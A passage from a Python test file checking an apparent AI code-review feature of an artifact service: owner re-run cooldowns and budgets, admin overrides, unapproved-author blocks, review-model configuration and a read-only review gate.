            html_sha256=hashlib.sha256(html).hexdigest(),
        )
        svc.repo.recompute_head(conn, pub["id"])
    return n


# -- round 4: owner re-runs are bounded ---------------------------------------------


def test_the_owner_cannot_re_run_right_after_an_error(env, monkeypatch):
    svc, _jobs, _notes = env
    _model(monkeypatch, _FakeModel(None))
    pub = _viewer_artifact(svc, SAFE)
    cr.run_code_review_job(_pending_run(svc, pub))
    with pytest.raises(ArtifactError) as exc:
        cr.rerun(pub, number=1, is_admin=False, repo=svc.repo)
    assert exc.value.code == "code_review_cooldown" and exc.value.status == 429
    # an admin is not bound by the cooldown
    assert cr.rerun(pub, number=1, is_admin=True, repo=svc.repo)["state"] == "pending"


def test_the_owner_has_a_re_run_budget_per_version(env, monkeypatch):
    svc, _jobs, _notes = env
    _model(monkeypatch, _FakeModel(None))
    pub = _viewer_artifact(svc, SAFE)
    cr.run_code_review_job(_pending_run(svc, pub))
    limit = cr.review_config()["rerun_limit"]
    assert limit == 3
    for _ in range(limit):
        _age_error(svc, pub)
        assert cr.rerun(pub, number=1, is_admin=False, repo=svc.repo)["state"] == "pending"
    _age_error(svc, pub)
    with pytest.raises(ArtifactError) as exc:
        cr.rerun(pub, number=1, is_admin=False, repo=svc.repo)
    assert exc.value.code == "code_review_rerun_budget" and exc.value.status == 429
    assert cr.rerun(pub, number=1, is_admin=True, repo=svc.repo)["state"] == "pending"


def test_the_owner_budget_window_resets(env, monkeypatch):
    import sqlalchemy as sa

    svc, _jobs, _notes = env
    _model(monkeypatch, _FakeModel(None))
    pub = _viewer_artifact(svc, SAFE)
    cr.run_code_review_job(_pending_run(svc, pub))
    for _ in range(cr.review_config()["rerun_limit"]):
        _age_error(svc, pub)
        cr.rerun(pub, number=1, is_admin=False, repo=svc.repo)
    with svc.repo.engine.begin() as conn:
        conn.execute(
            sa.text(
                "UPDATE artifact_versions SET code_review_rerun_window_at = now() - interval '25 hours' "
                "WHERE artifact_id = :pid AND number = 1"
            ),
            {"pid": pub["id"]},
        )
    _age_error(svc, pub)
    assert cr.rerun(pub, number=1, is_admin=False, repo=svc.repo)["state"] == "pending"


def test_the_owner_cannot_re_run_a_version_of_an_unapproved_author(env, monkeypatch, groups):
    svc, jobs, _ = env
    _model(monkeypatch, _FakeModel(None))
    pub = _viewer_artifact(svc, SAFE)
    v2 = _publish_as(svc, pub, "u2")
    pub = svc.repo.get(pub["id"])
    before = len(jobs.enqueued)
    with pytest.raises(ArtifactError) as exc:
        cr.rerun(pub, number=v2, is_admin=False, repo=svc.repo)
    assert exc.value.code == "viewer_data_author_not_approved" and exc.value.status == 409
    assert len(jobs.enqueued) == before
    assert svc.repo.get_version(pub["id"], v2)["code_review_state"] is None
    # an admin may still ask for the review (the route audits it as before)
    assert cr.rerun(pub, number=v2, is_admin=True, repo=svc.repo)["state"] == "pending"


# -- the configured model reaches the extractor -------------------------------------


def test_the_review_model_overrides_an_ai_block(monkeypatch):
    monkeypatch.setattr(
        "app.instance_config.load_instance_config",
        lambda: {"ai": {"provider": "anthropic", "api_key": "sk-test", "model": "claude-sonnet-5"}},
    )
    assert cr._extractor({"model": "claude-opus-5-5"})._model == "claude-opus-5-5"


def test_the_review_model_applies_with_env_only_credentials(monkeypatch):
    # No `ai:` block: the factory falls back to env credentials, and the
    # override must still win over the factory's default model.
    monkeypatch.setattr("app.instance_config.load_instance_config", dict)
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-test")
    assert cr._extractor({"model": "claude-opus-5-5"})._model == "claude-opus-5-5"


def test_no_review_model_keeps_the_default(monkeypatch):
    from connectors.llm.factory import DEFAULT_MODEL

    monkeypatch.setattr("app.instance_config.load_instance_config", dict)
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-test")
    assert cr._extractor({"model": None})._model == DEFAULT_MODEL


def test_the_read_only_gate_never_requests_a_review(env):
    """``schedule=False`` (PR review round 4): a document GET renders the
    hold for the status bar but must not mutate review state, so it answers
    the same hold without queueing a never-reviewed version."""
    svc, jobs, _ = env
    pub = _create(svc, content={"html": SAFE})
    svc.repo.set_data_settings(pub["id"], data_mode="viewer")  # bypasses the service hook
    pub = svc.repo.get(pub["id"])
    hold = cr.viewer_hold(pub, 1, repo=svc.repo, schedule=False)
    assert hold["error"] == "code_review_pending"
    assert not [k for k, _p, _key in jobs.enqueued if k == cr.JOB_KIND]
    assert svc.repo.get_version(pub["id"], 1).get("code_review_state") is None


def test_the_read_only_gate_does_not_re_request_a_stale_approval(env, monkeypatch):
    svc, _jobs, _notes = env
    _model(monkeypatch, _FakeModel({"verdict": "approve", "findings": []}))
    pub = _viewer_artifact(svc, SAFE)
    cr.run_code_review_job(_pending_run(svc, pub))
    monkeypatch.setattr(cr, "POLICY_VERSION", "2099-01-01.1")
    monkeypatch.setattr(cr, "request_review", lambda *a, **k: pytest.fail("a read-only gate queued a review"))
    assert cr.viewer_hold(pub, 1, repo=svc.repo, schedule=False)["error"] == "code_review_pending"
